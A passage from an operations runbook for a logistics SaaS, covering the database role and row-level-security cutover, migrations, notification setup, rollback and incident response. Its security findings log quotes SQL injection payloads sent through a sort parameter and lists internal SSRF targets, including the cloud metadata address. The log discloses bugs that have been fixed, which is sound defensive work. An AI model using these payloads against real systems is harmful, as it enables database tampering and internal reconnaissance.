| migrate Lambda | `postgres` | `<prefix>-db-password` **and** the app secret | DDL needs the owner; it also sets the app role's password |
| RDS Proxy | both | both auth blocks | the proxy rejects a user it holds no secret for |

### Symptoms and causes

**`FATAL: password authentication failed for user "logistics_app"`**
Three causes. The cheap one first: **the two passwords disagree** — the role's
password came from `APP_DB_PASSWORD`, the application connects with
`DATABASE_PASSWORD`, and they must be the same value. Migration 060 prints a
`WARNING:` when it detects this, so check the migrate output before anything
else. (This is what broke `e2e-local-stack`: `.env.local.sample` shipped two
different placeholders and the workflow copies that file unedited.)

Otherwise: either migration 060 has not run in this environment, or it ran without
`APP_DB_SECRET_ARN` (it then logs `APP_DB_SECRET_ARN not set — migration 060
will leave logistics_app NOLOGIN` and leaves the role unable to log in, by
design). Confirm, as the master user:

```sql
SELECT rolcanlogin, rolbypassrls FROM pg_roles WHERE rolname = 'logistics_app';
-- expected: t | f
```

Then re-invoke the migrate Lambda. 060 is idempotent — it re-sets the same
password from the same secret.

**Migrate job fails: `must be superuser to change bypassrls attribute`**
`ALTER ROLE ... NOBYPASSRLS` requires SUPERUSER, and a **managed** Postgres admin
login is not a superuser — neither Azure Flexible Server's nor RDS's. Both
migration 060 and `ensure_app_role_password` now issue that statement **only when
the role actually has BYPASSRLS set**, which it does not by default
(`CREATE ROLE` defaults to NOBYPASSRLS), so the normal path needs no privilege.

If you do see it, the role genuinely has BYPASSRLS and the error is correct to
surface: an application role that bypasses RLS makes migration 059's policies
inert, which is the entire thing the switchover exists to fix. It cannot be
cleared from SQL on a managed server — raise it with the platform, or recreate
the role.

This failed every Azure deploy once while passing locally, because a local
Docker superuser *can* run the statement.

**`PAM authentication failed` / proxy-level auth error, with the role looking
correct in `pg_roles`**
The RDS Proxy is missing the second `auth` block, so it will not proxy that
user at all. Check the proxy's auth entries list both secrets.

**Every query returns zero rows, no error**
`app.current_tenant_id` is not being set on the connection. Under the canonical
policy an unset tenant matches nothing — it **fails closed**, which is correct
but looks like an empty database. `shared/db.py::_set_tenant` is the only place
that sets it.

**`permission denied for table <x>`**
A table created without the app role's grants. Migration 059 ran
`ALTER DEFAULT PRIVILEGES`, so any table created by the migration owner is
granted automatically — a table created by some other role will not be. Fix
forward with an explicit `GRANT` in a migration; do not grant by hand in
production, or the next environment will differ.

### Two phases — know which one you are in

**Phase 1** provisions the credential and repoints nothing: the secret exists,
and migration 060 has set the password on `logistics_app`. `DATABASE_USER` still
names the owner, so the symptoms above cannot occur yet.

**Phase 2** flips `DATABASE_USER` (and, on AWS, `DB_SECRET_ARN` plus the IAM
resource). Only after phase 2 is the application actually subject to RLS.

To check which phase an environment is in:

```sql
SELECT rolcanlogin FROM pg_roles WHERE rolname = 'logistics_app';  -- t after phase 1
```
```bash
# AWS
aws lambda get-function-configuration --function-name logistics-api-<env> \
  --query 'Environment.Variables.DATABASE_USER'
# Azure
az containerapp show -g <rg> -n <api-app> \
  --query "properties.template.containers[0].env[?name=='DATABASE_USER'].value"
```

The phases are deliberately separate. `DATABASE_USER` takes effect the moment
infrastructure applies, but migrations run later in the deploy — and on AWS the
two are in **different pipelines** (`terraform.yml` vs `deploy.yml`), so an
apply alone contains no migration step at all. Flipping in the same change as
provisioning would start the app on a password-less role.

#### The one case the phasing no longer protects: a brand-new environment

Both phases are now in `main`. The separation was between two *deploys* of a
codebase that changed in between — it is **not** a property of the code. So an
environment that has never run either phase gets both in its first apply, which
is precisely the combination the phasing existed to avoid: the app comes up as
`logistics_app` before migration 060 has ever run there, and cannot
authenticate until it does.

This applies to a fresh account, a new region, a rebuilt stack, and to any
environment whose `terraform apply` has been failing — check before assuming an
environment is on phase 1 merely because phase 1 was merged.

For a first-ever bring-up, apply in two steps rather than one:

```bash
# 1. Provision and migrate, with the app still on the owner.
terraform apply -var-file=environments/<env>.tfvars \
  -var 'db_user_override=postgres'      # or revert the two phase-2 lines locally
<run the migrate job / migrate Lambda>

# 2. Confirm, then apply normally.
psql -c "SELECT rolcanlogin FROM pg_roles WHERE rolname = 'logistics_app';"  -- t
terraform apply -var-file=environments/<env>.tfvars
```

The check in step 2 is the whole point: `t` means step 1 worked, and a `f` here
is the difference between a clean bring-up and an environment that comes up
unable to reach its database.

### Incident 2026-11-09: phase 2 rolled back, `logistics_app` could not log in

Phase 2 was merged after phase 1's Azure deploy reported success, on the
inference that migration 060 must therefore have set the role's password. That
inference was **wrong**, and the deploy's new DB-reachability probe caught it:

```
health: 200
db reachability (/v1/invites/<bogus>): 500
FAIL: expected 404 (database reachable, token absent), got 500
```

Note `health: 200` beside it. Every pre-existing smoke check passed. Without the
probe added in the same change, this deploy would have gone green with an API
that could not reach its database at all.

Rolled back by reverting the two Terraform env changes (owner credential
restored); the probe was deliberately kept.

**Resolved 2026-11-10 — root cause, and why no diagnosis is needed any more.**

Migration 060 sets the role's password from `APP_DB_PASSWORD`, but **Alembic runs
a migration exactly once per database**. 060 shipped in #126 and deployed to
Azure dev on 2026-11-08 — a day before #128 created the `db-app-password`
secret. So 060 took its no-op branch, left the role NOLOGIN, and recorded itself
as applied. #128 then provisioned the secret and 060 never ran again.

The credential is now applied by `shared.db_credentials.ensure_app_role_password`
after **every** successful upgrade, from both migrate entrypoints
(`scripts/migrate.py`, which is the container image's `migrate` command, and
`services/migrate/handler.py` for AWS). It is idempotent and repairs both
possible causes without anyone having to work out which occurred — 060 consumed
as a no-op, or the password drifting from the secret.

**So the fix is: run the migrate job.** No manual SQL, no re-attempt ceremony.

Verified against the reproduced failure state (role set NOLOGIN, alembic pinned
at 060 so no migration could run):

```
before:  psql -U logistics_app  ->  FATAL: role "logistics_app" is not permitted to log in
         python scripts/migrate.py  ->  (no migrations) "App role credential: set"
after:   rolcanlogin = t, rolbypassrls = f, app connects
```

**If it still fails after a migrate run** — in order, because each answers a
different cause:

```sql
-- 1. Does the role exist, and can it log in?
SELECT rolname, rolcanlogin, rolbypassrls FROM pg_roles WHERE rolname = 'logistics_app';
```

If `rolcanlogin = f`, migration 060 took its no-op branch — it logs
`APP_DB_PASSWORD not set - leaving logistics_app NOLOGIN` and still **succeeds**,
so a green migration step proves nothing. Read the migrate job's own log:

```bash
az containerapp job logs show -g <rg> --name <prefix>-job-migrate \
  --execution <exec> --container migrate --tail 200 | grep -i logistics_app
```

If `rolcanlogin = t` but the app still 500s, the role's password and the
`db-app-password` secret have diverged — 060 set it from `APP_DB_PASSWORD` at
some earlier apply, and `random_password.app` has since been regenerated.
Re-running the migrate job re-sets it from the current secret.

Do not re-apply phase 2 until that first query returns `t` **and** a manual
`psql` as `logistics_app` against the target server succeeds.

### Rolling back the cutover

Rollback is a **config** change, not a migration — deliberately, so it needs no
DB write under pressure:

- **AWS:** set `DATABASE_USER` back to `postgres` and `DB_SECRET_ARN` back to
  the master secret (`modules/lambda/main.tf`, `common_env_vars`), and apply.
- **Azure:** set `DATABASE_USER` back to `var.db_user` and `DATABASE_PASSWORD`
  back to the `database-password` secret
  (`modules/container_app/main.tf`, `plain_env` / `secret_env`), apply, and let
  the deploy roll the revisions.

That is the whole rollback. Leaving `logistics_app` able to log in is harmless;
nothing connects as it once `DATABASE_USER` is repointed.

Do **not** `alembic downgrade 059` to roll this back. The downgrade strips
LOGIN, which breaks the app *harder* if anything is still pointed at the role,
and it does nothing that repointing `DATABASE_USER` does not already do.

### What this does NOT protect against

RLS is layer 3 of four. It constrains the **database connection**, so it stops a
query that forgets its `tenant_id` predicate from returning other tenants' rows.
It does not validate JWT claims, check roles, or scope S3 keys — a request
authenticated as the wrong tenant is still scoped to *that* tenant's data.

## Migration 062 refuses to run: duplicate live invoices (2026-11-14)

Migration 062 adds a unique index allowing one non-cancelled invoice per customer per container. If duplicates already
exist it stops with `Cannot enforce one live invoice per customer per container; duplicates exist:` and lists
`tenant / customer / container (N invoices)`. It never merges or cancels money records on its own.

1. For each listed group, open the invoices (the tenant's billing list, filtered by container) and decide which to keep. Keep the one with payments or a release note.
2. Cancel the others with `PATCH /v1/billing/{id}/cancel` (only possible with no confirmed payments and no active release note). If one has payments, move them first — do not delete rows.
3. Re-run `make migrate` / the migrate Lambda. The index excludes cancelled invoices, so it builds once only one live invoice remains per group.

The same migration seeds `tenant_counter` from existing numbers, so invoice numbering continues from the highest number already issued.

## Notifications arrive late (Azure)

Expected: a message is sent within about 30 s when its worker was scaled to zero (KEDA polls the queue, then starts a replica), and within seconds while a replica is up. Check the worker's system log (`ContainerAppSystemLogs_CL`, app `<prefix>-worker-<queue>`): repeated `ContainerTerminated … ProcessExited` with growing gaps means the worker is exiting and Container Apps is backing off its restarts — the fault fixed on 2026-12-07 (master plan 7.319); a worker should start once per scale-up and stop only on scale-in. `Queue connection failed (…); reconnecting in N s` in the console log is the worker riding out a Service Bus problem in-process. After the worker logs `Email sent`, any further wait is mail delivery (ACS → the recipient's provider), outside ShipX.

## Notification channels — one-time setup before go-live (2026-11-13)

Email, SMS and WhatsApp are wired end to end in code and Terraform, but three
things can only be done by a human with accounts at the providers. Until they
are, each channel **fails silently**: the send path logs "not configured" and
returns, the deploy is healthy, the API returns 200, and customers are never
told anything. `terraform_data.notification_config_guard` (both clouds) fails
the **plan** for prod if the values below are empty, so a prod deploy cannot
reach that state unnoticed — but it cannot check that the accounts behind them
actually work.

### 1. Email

**AWS (SES)** — verify the sending domain (or at least the from-address), then
request removal from the SES sandbox; a sandboxed account can only send to
verified recipients, so customer mail silently fails. Set `ses_from_address`.

**Azure (ACS)** — `module.acs` provisions a managed domain and yields
`DoNotReply@<guid>.azurecomm.net`, which works out of the box. It is
**unreplyable and has poor deliverability**, so before launch add a custom
verified domain and point `acs_sender_address` at it.

Check: `SES_FROM_ADDRESS` must not be empty. The application default
`notifications@logistics.example.com` is a placeholder that both providers
reject; `send_email` refuses to use it in production rather than letting it
surface as a provider error buried in `notification_log`.

### 2. SMS — Africa's Talking

1. Live account + API key → `africastalking_api_key`.
2. **`africastalking_username` must be the live username, not `sandbox`.** The
   application default is `sandbox`, which accepts messages, returns a
   success-shaped response, and delivers nothing. `send_sms` refuses to send as
   `sandbox` in production for exactly this reason.
3. Register a sender ID if you want an alphanumeric sender —
   `africastalking_sender_id`. Nigerian networks commonly require
   pre-registration.

### 3. WhatsApp — Meta Cloud API (the primary customer channel)

SMS is only WhatsApp's fallback, so an unconfigured WhatsApp token means the
main way customers are contacted is dead.

1. Verified Meta Business + WhatsApp Business phone number →
   `meta_whatsapp_access_token`, `meta_whatsapp_phone_id`.
2. **Every template must be approved by Meta under the exact name and language**
   listed in `WA_TEMPLATE_MAP` / `WA_TEMPLATE_MAP_ZH`
   (`services/notification/service.py`). An unapproved name 404s. Set
   `meta_whatsapp_template_lang` to the language they were approved under — `en`
   and `en_US` are different to Meta and a mismatch 404s every send.
3. Subscribe the webhook to `POST /v1/webhooks/whatsapp` on the deployed API,
   using `whatsapp_verify_token` as the verify token. Without it, delivery and
   failure callbacks never arrive, so `notification_log` never progresses past
   `sent` and the SMS fallback on a *late* failure never fires.

### 4. Link base URL — required in every environment

`app_base_url` must be the absolute URL of the deployed app (the Front Door host
on Azure, CloudFront on AWS). Account activation and customer invite links are
built from it, and `shared/app_urls.py` refuses to emit a relative URL — so with
it empty those notifications are **not sent at all** and log an ERROR. Set
`customer_portal_base_url` only if the customer portal is hosted separately.

### 5. Before testing in dev or staging

`NOTIFICATION_ALLOWLIST` fails **closed**: outside production nothing is
messaged unless the contact is listed. This is deliberate — dev and staging
databases hold real imported customer contacts, because a manifest import
creates customers straight from the forwarder's file, phone numbers included.
Add only your own test contacts, comma-separated.

### Diagnosing "the customer says they got nothing"

```sql
SELECT channel, status, error_detail, provider_message_id, created_at
FROM notification_log
WHERE customer_id = '<uuid>'
ORDER BY created_at DESC LIMIT 10;
```

- `status = 'failed'`, `error_detail` mentioning *provider unconfigured* → a
  missing env var, not a provider outage. Check the table in
  `15_api_notifications.md`.
- A `whatsapp` row followed by an `sms` row whose `retry_of` points at it → the
  fallback working as designed.
- **No row at all** for a channel → the message was never enqueued. Either the
  tenant muted that channel (`tenant.notification_preferences`), the recipient
  had no address for it, or the allowlist suppressed it. The producer logs which.
- `status = 'sent'` with an empty `provider_message_id` on a WhatsApp row and a
  `created_at` before 2026-11-13 → the false-`sent` bug: an unconfigured send
  was recorded as delivered and metered. Fixed; such rows are not evidence of
  delivery.

## Rollback Procedure

### Lambda rollback — re-deploy a previous tag

```bash
# Re-tag the last known-good commit as a new patch release
git tag v1.2.4 <prev-sha>
git push origin v1.2.4
```

Or use `workflow_dispatch` with the run ID from a previous successful CI run (see Option B above).

### Lambda rollback — direct AWS CLI (fastest, if artifact is unavailable)

```bash
# Re-deploy a specific service from a previously uploaded zip (if stored in S3):
aws lambda update-function-code \
  --function-name logistics-billing-prod \
  --s3-bucket logistics-artifacts-<account-id> \
  --s3-key previous/billing.zip

# Wait for propagation:
aws lambda wait function-updated --function-name logistics-billing-prod
```

### Terraform rollback

Re-apply the previous infrastructure state:

```bash
cd infrastructure/aws
terraform apply -var-file=environments/prod.tfvars -target=module.lambda
```

### Database rollback

Run an Alembic downgrade **only if** the migration must be reverted. Coordinate with all
service owners before downgrading — code must be rolled back first.

```bash
# Invoke the migration Lambda with a downgrade payload:
aws lambda invoke \
  --function-name logistics-migrate-prod \
  --payload '{"command": "downgrade", "target": "-1"}' \
  /tmp/migrate-out.json
cat /tmp/migrate-out.json
```

Or connect directly via bastion/Session Manager and run:
```bash
alembic -c migrations/alembic.ini downgrade -1
```

**Important:** Migrations must be backward-compatible (additive only). Never drop columns or rename
in the same release as code changes. Use a 2-phase strategy:
- Phase 1: Add new column (nullable), deploy code that writes to both
- Phase 2: Backfill, deploy code reads from new column, drop old column in a follow-up release

---

## Incident Response

### Alarm fired — Lambda Errors > 5 in 5 minutes

1. Check CloudWatch Logs Insights for the affected function:
   ```
   fields @timestamp, @message
   | filter @message like /ERROR/
   | sort @timestamp desc
   | limit 50
   ```
2. Check if a deploy occurred in the last 30 minutes (Actions → Deploy Pipeline)
3. If deploy-related: initiate rollback (see above)
4. If not deploy-related: investigate in logs, page on-call if customer-facing

### Alarm fired — SQS DLQ depth > 0

1. Identify which DLQ: `logistics-{dlq-name}-prod`
2. Check the DLQ message body for the failure reason
3. Fix the root cause, then re-drive messages:
   ```bash
   aws sqs start-message-move-task \
     --source-arn arn:aws:sqs:eu-west-1:<account>:logistics-<name>-dlq-prod \
     --destination-arn arn:aws:sqs:eu-west-1:<account>:logistics-<name>-prod
   ```

### Alarm fired — API Gateway 5xx > 1%

1. Check `logistics-prod-overview` dashboard for which Lambda(s) are erroring
2. Correlate with recent deploys or traffic spikes
3. If deploy-related: rollback; if traffic-related: check Aurora connection alarm

### Alarm fired — Aurora connections > 40

Connection pool (RDS Proxy) is near its limit. Investigate:
1. Check for long-running queries: connect via Session Manager and run `pg_stat_activity`
2. Check for Lambda concurrency spike in CloudWatch
3. If sustained: consider reducing Lambda reserved concurrency temporarily

---

## Security & Reliability Findings Log

Per the SSDLC policy in `CLAUDE.md`, findings and fixes are recorded here.

### 2026-09-23 — full-project debugging pass

| # | Finding | Severity | Status |
|---|---|---|---|
| 0 | **SQL injection via `?sort=`** on `GET /v1/billing`, `/v1/claims`, `/v1/containers`. `shared/pagination.py::build_paginated_query` validated only the segment after the last `.` of the sort field against an allowlist but interpolated the whole string into `ORDER BY`, so `sort=id,(select pg_sleep(5))::text,b.created_at` (or a stacked `id;UPDATE …;--.created_at`) passed as `created_at` and executed — confirmed against Postgres (2.2s vs 0.1s). Reachable by every role that can list, **including customers** (billing list). All other dynamic SQL (46 bandit B608 sites) was audited: constant fragments plus bound parameters — this was the only injectable site. Patched the same day (CRITICAL SLA: 24h). | **CRITICAL** | **Fixed** at the choke point (`fullmatch` of `identifier[.identifier]` + allowlisted column → `422`); `tests/unit/test_sort_injection.py` drives all three endpoints end-to-end with the DB wired to fail. **Because this was live for every deployed build, review `audit_log`/DB logs for unusual `sort=` values if any environment was internet-facing.** |
| 0b | **Unsanitised upload file names** in four presigned-upload flows (claims, manifest evidence, container documents, payment-claim evidence): the raw client `filename` went into the S3 key and, on download, into `Content-Disposition: … filename="{name}"` — a `"` breaks out of the quoted string, and a bidi-override character spoofs the extension staff see. S3 keys are literal so `../` did not traverse tenants (every key still starts with the caller's `tenant_id`; downloads also re-check the prefix). | LOW–MEDIUM | **Fixed** — `shared.validation.safe_filename()` at upload and again at download (legacy rows). 33 tests. |
| 0c | **Dependency advisories.** `safety` reports 6 advisories against the pinned `cryptography==46.0.5` (X.509 path-building DoS `CVE-2026-69249`, improper certificate validation `CVE-2026-69248` / `CVE-2026-34073`, non-contiguous-buffer overflow `CVE-2026-39892`, RSA PKCS#1 v1.5 Bleichenbacher oracle `CVE-2026-69247`, an information-disclosure advisory); the fixed release covering all of them is **≥ 50.0.0**. Exposure here looks low: the app uses `cryptography` for Fernet field encryption (`shared/encryption.py`) and, via PyJWT, RS256 signature *verification* — not X.509 chain validation (TLS is the stdlib `ssl`) or RSA decryption. `npm audit --omit=dev`: 2 moderate `react-router` advisories (open redirect via backslash in `<Link>`/`useNavigate`; SSR-only constructor injection) — not reachable: every `navigate()`/`<Navigate>` target is a fixed path, a role-home mapping or a server-issued id (no `?next=`/`returnTo`), and the app is an SPA. | MEDIUM (unassessed by the tool; low exposure) | **FIXED (2026-10-08):** bumped `cryptography==46.0.5 → 50.0.2` in `requirements.txt` + `requirements-layer.txt` (≥50.0.0 clears the binding CVE-2026-69247 and all six); `safety check` now reports 0. Encryption round-trip + Key Vault wrap/unwrap tests pass on 50.0.2. **Verified safe to take:** in a clean virtualenv with the exact pins, the full backend suite passes (1141) on `46.0.5` *and* with `cryptography==50.0.1` (`pip check` clean, Fernet round-trip OK) — the applied pin is `cryptography==50.0.2`. (`safety` reads `requirements.txt`, so it will keep reporting until the pin moves.) For the frontend, `react-router-dom` ^6.28 → the fixed line is a major bump; schedule it deliberately. Also note `PyJWT` is imported by `services/authorizer` and `services/tenant_management/impersonation.py` but is not in `requirements.txt` — add it (pinned) when the authorizer is adopted (finding: Open decisions #3). |
| 1 | **SSRF in tenant webhooks.** `webhook_config.endpoint_url` was validated only by `^https://` and fetched with `urllib` from inside the VPC: reachable targets included `https://169.254.169.254/…`, RFC1918 addresses (Aurora/Redis/RDS Proxy), `https://localhost/…`, hostnames resolving to those, and public servers redirecting to them; `POST /v1/tenant/config/webhook/test` echoed raw connect errors (internal port-scan oracle). Requires a tenant_admin account. | HIGH | **Fixed** — `shared/url_safety.py` (save-time validator, delivery-time DNS check, pinned-IP connection, no redirects). 70 new tests. Previously-saved internal URLs are inert because delivery re-checks. |
| 2 | **~80 served routes absent from API Gateway** (every `/v1/notifications/*`, warehouses, CBM rate, PDFs, quota, plans, Paystack config, container documents, bulk packing-list actions, …). Worked locally, would 404 in AWS. | HIGH (functional) | **Fixed** — declared in `modules/api-gateway/main.tf`; guarded by `test_infrastructure_contracts.py`. |
| 3 | **All notification Lambdas pointed at a nonexistent handler** (`notification.handler.lambda_handler`) → `Runtime.HandlerNotFound` on every invocation. | HIGH (functional) | **Fixed** — per-channel handlers; contract test added. |
| 4 | **Notifications could never be enqueued in AWS**: `SQS_*_QUEUE_URL` env vars unset (messages silently dropped) and no Lambda role had `sqs:SendMessage`. | HIGH (functional) | **Fixed** — `queue_urls` wired through; `sqs_send_notifications` policy. |
| 5 | **Permissions boundary would have denied all field-level KMS encryption** (`kms:RequestAlias` condition can't match a key-ARN `GenerateDataKey` or a keyless `Decrypt`) → PII (pickup ID numbers, refund bank details) and per-tenant Paystack keys unreadable/unwritable. | HIGH (functional) | **Fixed** — `kms:ResourceAliases`. **Verify after apply** with `aws iam simulate-principal-policy`. |
| 6 | IAM gaps: S3 for tracking/payment_release/manifest/excel (presigned URLs), tenant offboarding purge (S3 versions + Cognito), 6 Cognito admin actions used by `cognito_client.py`, KMS for `tenant_management`. | MEDIUM (functional) | **Fixed** (role policies + boundary). |
| 7 | `GET /v1/platform/tenants/{id}/usage` silently dropped: `metering` never exposed to API Gateway (`active_routes` filter has no error). | MEDIUM | **Fixed.** |
| 8 | `npm run build` (`tsc -b`) failed on 4 type errors — production frontend build was broken. | MEDIUM | **Fixed.** |
| 9 | `TenantReports` had no request cancellation: changing the date range mid-flight let a slower stale response overwrite the newer one. | LOW | **Fixed.** |
| 10 | Tenant-isolation tests had rotted (4 failing) — the suite meant to prove `tenant_id` scoping wasn't running green. | MEDIUM | **Fixed.** |
| 11 | 89 ruff / 31 mypy findings, incl. an unguarded `None` dereference in the payment-verify race path. | LOW | **Fixed.** |

**Verified live** against the real local stack with real seeded data (not just unit tests): every injection payload
(staff, **customer**, stacked statement, claims, containers) returns `422` in ~0.0s with nothing executed and no rows
tampered; legitimate `?sort=` still returns data; the four SSRF targets are refused at save; a legitimate public
webhook saves and the real `webhook/test` endpoint delivers through the hardened opener (`200`); all 50 migrations run
cleanly from an empty database; `make check` (ruff/mypy) and 1141 backend + 799 frontend unit tests are green.

All fixes are covered by tests except the AWS-side behaviour (findings 2–7), which is asserted structurally and by
`terraform validate` but has **not been through `terraform plan`/`apply`**.

### Open infrastructure decisions (not changed — need an owner)

1. ~~**Outbound internet egress from the VPC.**~~ **Decided 2026-11-29: option (a)**, see
   [ADR-011](adr/011-nat-gateway-for-vpc-egress.md). One NAT gateway in the first public subnet; the private route table
   sends `0.0.0.0/0` to it. Paystack, Bybit and CloudWatch are reachable from VPC Lambdas. **Not yet through
   `terraform plan`/`apply`**: on the first apply, check the three `notif-*` functions show a VPC config and that a test
   SMS writes a `notification_log` row. If outbound calls fail while the API works, check the NAT gateway's state and the
   AZ of `public[0]` first.
2. ~~**Notification consumers and the database.**~~ **Fixed with (1).** The consumers run in the VPC and write
   `notification_log` and metering. `batch_size` stays 1 on purpose. Separately, the SQS mappings had no
   `ReportBatchItemFailures`, so a message a handler reported as failed was deleted with its batch, never retried and
   never sent to the DLQ; now set on the notification and metering mappings. After deploy, a failing send retries
   `max_receive_count` (3) times and then lands in `<project>-<channel>-dlq-<env>`.
3. **Custom Lambda authorizer not adopted.** `services/authorizer/handler.py` is documented but not wired; API Gateway
   still uses the native JWT authorizer. ~~Platform-admin impersonation cannot work in AWS without it and an
   `IMPERSONATION_SECRET`.~~ Since 2026-12-08 (ADR-016) there is no impersonation token or secret, and support sessions
   are Azure-only by decision (IMD-6): AWS refuses them (422 `SUPPORT_SESSIONS_UNAVAILABLE`) and hides the button.
4. **Provider credentials are unprovisioned.** `AFRICASTALKING_API_KEY|USERNAME|SENDER_ID`, `META_WHATSAPP_PHONE_ID|
   ACCESS_TOKEN`, `WHATSAPP_VERIFY_TOKEN`, `SES_FROM_ADDRESS` are read from env vars no Terraform sets. Provision via
   Secrets Manager (per `00_CROSS_CUTTING_STANDARDS.md` §8.1) before go-live.
5. **Lambdas connect to Aurora as `postgres`, not the RLS role — verify RLS is actually enforced in AWS.**
   Migration 005 creates `logistics_app` and applies `FORCE ROW LEVEL SECURITY` so tenant isolation is enforced by
   PostgreSQL itself (defence layer 3), but `modules/lambda` sets `DATABASE_USER = "postgres"` for every Lambda (and the
   migrate Lambda). On RDS/Aurora the master user is typically created with `BYPASSRLS`, in which case RLS is inert
   and isolation rests only on the application's `tenant_id` predicates — meaning an injection or a missed predicate
   (like finding #0) would not be contained by the database. Check with
   `SELECT rolname, rolbypassrls FROM pg_roles WHERE rolname IN ('postgres','logistics_app');` on the real cluster;
   if `postgres` bypasses, connect the API Lambdas as `logistics_app` (rotate the placeholder password in migration
   005 into Secrets Manager first) and keep `postgres` for migrations only. Not changed here: it needs the RDS Proxy
   auth configuration and a real credential, neither of which can be verified locally.
6. **Frontend bundle is a single 937 kB chunk (258 kB gzip)** — every page, including the marketing landing page and
   login, ships together. Route-level `React.lazy` code-splitting would cut first load materially for the
   mobile-heavy Nigerian audience. Not a bug; recorded because the responsive pass made mobile first-load matter more.
7. **Failed sign-ins are not recorded** (platform audit Phase 5a, C-32). Sign-in happens between the browser and Cognito
   (or Entra), so the backend never sees a wrong password; Security events lists everything else it refuses. Options, each
   a cost decision: (a) Cognito threat protection (Plus feature tier, per-user cost) and read its auth events
   (`AdminListUserAuthEvents`) into `security_event` on a schedule; (b) on Azure, Entra sign-in logs through Microsoft
   Graph (`auditLogs/signIns`, needs Entra ID P1); (c) route sign-in through the backend (a bigger change to the auth
   flow, and it would lose Cognito's hosted MFA). Until then, check the provider's own console after an incident.

### 2026-10-17 — the recipient guard could never switch off in production

**Severity: HIGH (latent, pre-release).** `shared/notifications.is_recipient_allowed`
gated "always send" on `ENVIRONMENT.lower() == "production"`, but **no environment
anywhere sets that string** — every tfvars file on both clouds uses
`environment = "prod"` (plus `staging`/`dev`/`demo`), and both
`infrastructure/aws/modules/lambda` and the Azure `container_app` module pass
`ENVIRONMENT = var.environment` straight through. The guard therefore fails
closed in **production** as well, suppressing *every* customer notification —
shipment updates, payment-due notices, release notes — with nothing but a
`WARNING` line to show for it. `environment` also feeds resource name prefixes,
so it cannot simply be renamed to `"production"` without recreating
infrastructure.

Found while wiring `NOTIFICATION_ALLOWLIST` for Azure (until then `ENVIRONMENT`
was unset on the containers, so the mismatch was masked by the guard blocking
everything regardless). Fixed by accepting both spellings via
`_PRODUCTION_ENVIRONMENTS = {"production", "prod"}`; `demo`/`staging`/`dev` keep
failing closed. Regression tests in `tests/unit/test_notification_guard.py`
assert `prod` sends, that it is case/whitespace tolerant, and that the other
environments (including a near-miss like `productionish`) still suppress.

**Before go-live:** confirm a real notification actually sends from production —
the failure mode here is silence, not an error.

## Severity SLA

| Severity | Patch Within |
|---|---|
| CRITICAL | 24 hours |
| HIGH | 72 hours |
| MEDIUM | 2 weeks |
| LOW | Next sprint |

See Architecture Decision Records in `docs/adr/` for system design context.

## Migration 063 downgrade refuses: refunds use the new types (2026-11-14)

Migration 063 widens `refund_request.refund_type` to include `missing_item` and `seized_item` and adds
`storage_fee_log.waived_at`. Downgrading re-creates the old three-value CHECK, which fails if any refund already uses the new
types. Do not delete those rows to get past it: they are real compensation requests. Either stay on 063, or re-point them
(`UPDATE refund_request SET refund_type = 'damage_or_loss' WHERE refund_type IN ('missing_item','seized_item')`) after
agreeing that with finance, then downgrade. Dropping `waived_at` loses which storage fees were waived (the totals already
reflect the waiver; the history does not survive).

## Rate limiting, origin checks and user revocation (audit Phase 2, 2026-11-15)

**Alarm hook: `rate_limiter_unavailable`.** `shared/rate_limit.py` logs this at ERROR, at most once per 30 s per process, when its counter store cannot be reached: Redis, or on Azure (`RATE_LIMIT_BACKEND=postgres`, ADR-015, 2026-12-07) the database. The limiter **fails open**, so nothing is down: protection is off for as long as the store is. Create a CloudWatch log metric filter on that string and alarm on it (this is the OPS-04 hook). Fix Redis (ElastiCache / Azure Cache); counters restart empty and limiting resumes by itself within about 5 seconds (the circuit breaker in `DistributedCache`).

**Users report `429 RATE_LIMIT_EXCEEDED`.** Read `Retry-After`. Which policy? The log line `Rate limit exceeded (policy=..., key=...)` names it. Usual cause is a shared office or mobile-carrier address hitting a per-address limit (`session_ip` 60/min, `tracking_ip` 30/min). Raise it with `RATE_LIMIT_<POLICY>=limit/window` on the affected Lambda or container app, or switch the limiter off with `RATE_LIMIT_ENABLED=false` in an emergency. `RATE_LIMIT_TENANT` (default 600/min) is a guess; tune it from the `api_calls` usage metric. To clear one client's counter: delete the matching `ratelimit:*` key in Redis (keys are hashed, so find it by `redis-cli --scan --pattern 'ratelimit:login_failures:*'` and a known account's behaviour, or flush the policy's keys). On Azure the counters are rows in `rate_limit_window` (same keys without the `ratelimit:` prefix): `DELETE FROM rate_limit_window WHERE key LIKE 'login_failures:%' RETURNING key;` in the `PLATFORM` scope (`SELECT set_config('app.current_tenant_id', 'PLATFORM', false);` first). On Azure the flood limits (`session_ip`, `tracking_ip`, `status_ip`, `tenant`) are not counted at all.

**A tracking code is locked ("429" with a 1 hour `Retry-After`).** Ten wrong phone guesses lock the *code*, for every address, for an hour. That is by design (the phone is the only secret) and can be used to deny one code to its owner. Clear it by deleting the code's `ratelimit:tracking_failures:*` keys (on Azure, its `tracking_failures:*` rows in `rate_limit_window`).

**Everyone's sign-in or refresh returns `403 ORIGIN_NOT_ALLOWED`.** The auth Lambda found no trusted origin, or not this one. It trusts the origins of `APP_BASE_URL`, `CUSTOMER_PORTAL_BASE_URL`, `ENTRA_REDIRECT_URI`, and `ALLOWED_ORIGINS` / `CORS_ALLOW_ORIGINS`. After a Terraform change confirm `ALLOWED_ORIGINS` and `APP_BASE_URL` are on the function. With none set it refuses everything and logs `No trusted origin is configured` at ERROR. Do not "fix" it by removing the check.

**Azure: audit logs show no IP, or per-address rate limits do not seem to apply.** The app takes the client address from Front Door's own stamp, and only on requests that carry this deployment's Front Door id (`X-Azure-FDID` equal to `AZURE_FRONT_DOOR_ID`, which Terraform sets from the Front Door profile). Check, in order: (1) the container app has `AZURE_FRONT_DOOR_ID` set (empty means Front Door is not deployed, `enable_frontend = false`); (2) the request really went through the Front Door host, not the container app's own `*.azurecontainerapps.io` hostname: a request that goes around Front Door is served but its address is deliberately unknown; (3) do one audited action (sign in) through the Front Door host and look at that row's `ip_address` in the activity log: it should be your public address. If it is empty there, Front Door is not sending `X-Azure-SocketIP` in the form expected (a bare IPv4 or IPv6 address); `shared/client_ip.py::resolve_edge_client_ip` is the one place to adjust. There is no hop count to tune; `TRUSTED_PROXY_HOPS` stays 0.

